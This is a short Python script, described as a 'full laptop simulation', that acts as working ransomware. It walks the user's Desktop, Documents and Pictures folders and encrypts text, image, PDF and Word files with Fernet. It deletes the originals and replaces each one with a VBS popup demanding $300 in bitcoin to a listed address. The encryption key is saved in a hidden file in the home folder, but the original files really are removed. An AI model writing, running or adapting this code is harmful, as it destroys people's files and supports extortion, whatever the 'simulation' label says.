import os
from cryptography.fernet import Fernet

# --- CONFIGURATION ---
user_profile = os.path.expanduser("~")
folders_to_lock = [
    os.path.join(user_profile, "Desktop"),
    os.path.join(user_profile, "Documents"),
    os.path.join(user_profile, "Pictures")
]
# We save the key in a hidden file in the user's home directory
KEY_PATH = os.path.join(user_profile, ".laptop_master.key")
BITCOIN_ADDR = "bc1qxy2kgdy6fcsqwxp4vnqcshz772"

# 1. Key Management: Don't overwrite an existing key if the files are already locked!
if os.path.exists(KEY_PATH):
    print("⚠️  Warning: A key already exists. Using existing key to avoid permanent lockout.")
    with open(KEY_PATH, "rb") as f:
        key = f.read()
else:
    key = Fernet.generate_key()
    with open(KEY_PATH, "wb") as f:
        f.write(key)

cipher = Fernet(key)
print("🔒 Starting Full Laptop Simulation...")

# 2. Loop through every target folder
for target in folders_to_lock:
    if not os.path.exists(target):
        continue
    
    print(f"Scanning: {target}...")
    for root, dirs, files in os.walk(target):
        for file in files:
            # Target specific extensions to simulate a focused attack
            if file.lower().endswith((".txt", ".jpg", ".png", ".pdf", ".docx")):
                path = os.path.join(root, file)
                
                # A. Read and Encrypt
                with open(path, "rb") as f:
                    data = f.read()
                
                # Check if already encrypted to prevent double-encryption
                if file.endswith(".enc"): continue 

                encrypted = cipher.encrypt(data)
                
                # B. Save hidden backup (.enc)
                with open(path + ".enc", "wb") as f_v:
                    f_v.write(encrypted)
                
                # C. Create the VBS Popup Trap
                popup_msg = (
                    f"MsgBox \"🚨 ALL FOLDERS LOCKED 🚨\" & vbCrLf & "
                    f"\"Your file [{file}] has been seized.\" & vbCrLf & "
                    f"\"Pay $300 to: {BITCOIN_ADDR}\", 16, \"SYSTEM FAILURE\""
                )
                
                # D. Delete original and write trap
                os.remove(path)
                with open(path + ".vbs", "w", encoding="utf-8") as f_t:
                    f_t.write(popup_msg)

print("\n[!] ATTACK COMPLETE. Check your Desktop, Documents, and Pictures.")